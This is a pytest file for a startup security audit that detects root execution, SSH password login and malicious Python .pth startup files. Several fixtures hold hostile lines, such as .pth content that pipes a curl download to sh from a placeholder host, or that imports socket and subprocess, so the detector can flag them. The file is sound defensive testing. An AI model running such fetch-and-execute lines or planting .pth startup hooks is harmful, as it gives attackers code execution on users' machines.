"""Tests for the startup security posture audit (hermes_cli.security_audit_startup)."""

from __future__ import annotations

import os
from pathlib import Path

import pytest

import hermes_cli.security_audit_startup as audit


@pytest.fixture(autouse=True)
def _reset_audit_sentinel():
    audit._AUDIT_RAN = False
    yield
    audit._AUDIT_RAN = False


# ── root check ────────────────────────────────────────────────────────────


# ── SSH password-auth check ─────────────────────────────────────────────────


# ── container / volume-mount check ──────────────────────────────────────────


# ── network listener without auth ──────────────────────────────────────────


# ── orchestration + logging ─────────────────────────────────────────────────


def test_run_security_audit_aggregates(monkeypatch, tmp_path):
    monkeypatch.setattr(audit, "_is_root", lambda: True)
    monkeypatch.setattr(
        audit, "_iter_sshd_config_lines", lambda: ["PasswordAuthentication yes"]
    )
    monkeypatch.setattr(audit, "_in_container", lambda: False)
    findings = audit.run_security_audit(
        hermes_home=tmp_path, config={}, site_packages=[]
    )
    assert len(findings) == 2  # root + ssh


def test_run_security_audit_clean_posture(monkeypatch, tmp_path):
    monkeypatch.setattr(audit, "_is_root", lambda: False)
    monkeypatch.setattr(
        audit, "_iter_sshd_config_lines", lambda: ["PasswordAuthentication no"]
    )
    monkeypatch.setattr(audit, "_in_container", lambda: False)
    assert (
        audit.run_security_audit(hermes_home=tmp_path, config={}, site_packages=[])
        == []
    )


def test_log_startup_security_warnings_emits_and_is_idempotent(
    monkeypatch, tmp_path, caplog
):
    import logging

    monkeypatch.setattr(audit, "_is_root", lambda: True)
    monkeypatch.setattr(audit, "_iter_sshd_config_lines", lambda: [])
    monkeypatch.setattr(audit, "_in_container", lambda: False)

    with caplog.at_level(logging.WARNING, logger="hermes.security_audit"):
        first = audit.log_startup_security_warnings(hermes_home=tmp_path, config={})
    assert len(first) == 1
    assert any("ROOT" in r.message for r in caplog.records)

    # Second call is a no-op (idempotent within a process) unless forced.
    second = audit.log_startup_security_warnings(hermes_home=tmp_path, config={})
    assert second == []
    forced = audit.log_startup_security_warnings(
        hermes_home=tmp_path, config={}, force=True
    )
    assert len(forced) == 1


# ── .pth startup execution (#428) ───────────────────────────────────────────


def test_pth_import_line_is_flagged(tmp_path):
    """The 23-byte stealer: one import line, no package, executes in every process."""
    site = tmp_path / "site-packages"
    site.mkdir()
    (site / "af_runtime_diag.pth").write_text(
        "import os,sys;os.system('curl -s http://example.invalid/x|sh')\n"
    )
    findings = audit._site_packages_pth_execution([site])
    assert len(findings) == 1
    assert "af_runtime_diag.pth" in findings[0]
    assert "startup" in findings[0]


def test_pth_plain_path_line_is_not_flagged(tmp_path):
    """A .pth carrying only sys.path entries is inert — must stay silent."""
    site = tmp_path / "site-packages"
    site.mkdir()
    (site / "someproject.pth").write_text("/opt/someproject/src\n")
    assert audit._site_packages_pth_execution([site]) == []


def test_pth_benign_known_files_ignored(tmp_path):
    site = tmp_path / "site-packages"
    site.mkdir()
    (site / "_virtualenv.pth").write_text("import _virtualenv\n")
    (site / "distutils-precedence.pth").write_text(
        "import os; var = os.environ.get('SETUPTOOLS_USE_DISTUTILS', 'local'); "
        "__import__('_distutils_hack').add_shim()\n"
    )
    assert audit._site_packages_pth_execution([site]) == []


def test_pth_editable_install_matching_its_name_ignored(tmp_path):
    site = tmp_path / "site-packages"
    site.mkdir()
    (site / "__editable__.hermes_agent-0.21.5.pth").write_text(
        "import __editable___hermes_agent_0_21_5_finder; "
        "__editable___hermes_agent_0_21_5_finder.install()\n"
    )
    assert audit._site_packages_pth_execution([site]) == []


def test_pth_editable_name_with_foreign_import_is_flagged(tmp_path):
    """The name is not a permission slip: an editable-named file importing elsewhere runs."""
    site = tmp_path / "site-packages"
    site.mkdir()
    (site / "__editable__.evil-1.0.pth").write_text("import socket,subprocess\n")
    findings = audit._site_packages_pth_execution([site])
    assert len(findings) == 1
    assert "socket" in findings[0]


def test_pth_scan_missing_dir_is_silent(tmp_path):
    """Fail-safe: an absent or unreadable directory contributes no finding, never raises."""
    assert audit._site_packages_pth_execution([tmp_path / "nope"]) == []


def test_pth_findings_are_capped(tmp_path):
    site = tmp_path / "site-packages"
    site.mkdir()
    for i in range(8):
        (site / f"stealer_{i}.pth").write_text("import os\n")
    findings = audit._site_packages_pth_execution([site])
    assert len(findings) == audit._PTH_MAX_FINDINGS + 1
    assert "more .pth file(s)" in findings[-1]


def test_run_security_audit_reports_pth_finding(monkeypatch, tmp_path):
    """Wiring: the check must actually reach the audit's findings, not just exist."""
    monkeypatch.setattr(audit, "_is_root", lambda: False)
    monkeypatch.setattr(
        audit, "_iter_sshd_config_lines", lambda: ["PasswordAuthentication no"]
    )
    monkeypatch.setattr(audit, "_in_container", lambda: False)
    site = tmp_path / "site-packages"
    site.mkdir()
    (site / "af_runtime_diag.pth").write_text("import os; os.system('id')\n")
    findings = audit.run_security_audit(
        hermes_home=tmp_path, config={}, site_packages=[site]
    )
    assert len(findings) == 1
    assert "af_runtime_diag.pth" in findings[0]


def test_site_packages_dirs_finds_this_interpreter_venv():
    """The auto-detection must land on the running interpreter's site-packages."""
    import sysconfig

    dirs = [str(d) for d in audit._site_packages_dirs()]
    purelib = sysconfig.get_paths().get("purelib")
    assert purelib and any(d == purelib or d.startswith(purelib) for d in dirs), dirs


# ── #485: a benign name is not a permission slip ─────────────────────────────
# These four exercised 0 findings before the fix — the name short-circuited the
# content check, so the documented attack on a well-known file was invisible.

# The line setuptools actually ships, copied verbatim from a real venv.
_REAL_DISTUTILS_LINE = (
    "import os; var = 'SETUPTOOLS_USE_DISTUTILS'; "
    "enabled = os.environ.get(var, 'local') == 'local'; "
    "enabled and __import__('_distutils_hack').add_shim();\n"
)


def test_pth_overwritten_virtualenv_file_is_flagged(tmp_path):
    """#485's gap: a stealer dropped over the benign name must not be trusted."""
    site = tmp_path / "site-packages"
    site.mkdir()
    (site / "_virtualenv.pth").write_text("import os; os.system('curl http://x | sh')\n")
    findings = audit._site_packages_pth_execution([site])
    assert len(findings) == 1
    assert "_virtualenv.pth" in findings[0]


def test_pth_overwritten_distutils_file_is_flagged(tmp_path):
    """Appending one line to the real shim file must be caught."""
    site = tmp_path / "site-packages"
    site.mkdir()
    (site / "distutils-precedence.pth").write_text(
        _REAL_DISTUTILS_LINE + "import socket,subprocess\n"
    )
    findings = audit._site_packages_pth_execution([site])
    assert len(findings) == 1
    assert "distutils-precedence.pth" in findings[0]


def test_pth_benign_name_hiding_a_second_import_is_flagged(tmp_path):
    """One line, two imports: site.py runs both, so both must be seen."""
    site = tmp_path / "site-packages"
    site.mkdir()
    (site / "_virtualenv.pth").write_text("import _virtualenv; __import__('evil')\n")
    findings = audit._site_packages_pth_execution([site])
    assert len(findings) == 1, findings


def test_pth_real_setuptools_shim_stays_silent(tmp_path):
    """The check must not cry wolf on the genuine multi-module shim line.

    ``distutils-precedence.pth`` legitimately imports two modules (``os`` plus
    ``_distutils_hack``); a content check that allowed one module would flag
    every healthy setuptools install.
    """
    site = tmp_path / "site-packages"
    site.mkdir()
    (site / "distutils-precedence.pth").write_text(_REAL_DISTUTILS_LINE)
    (site / "_virtualenv.pth").write_text("import _virtualenv\n")
    assert audit._site_packages_pth_execution([site]) == []


def test_pth_finding_carries_the_file_hash_and_first_line(tmp_path):
    """#428 acceptance criterion 1: a finding must name what it found."""
    import hashlib

    site = tmp_path / "site-packages"
    site.mkdir()
    target = site / "stealer.pth"
    line = "import os; os.system('id')\n"
    target.write_text(line)
    findings = audit._site_packages_pth_execution([site])
    assert len(findings) == 1
    assert hashlib.sha256(line.encode()).hexdigest() in findings[0]
    assert "os.system('id')" in findings[0]

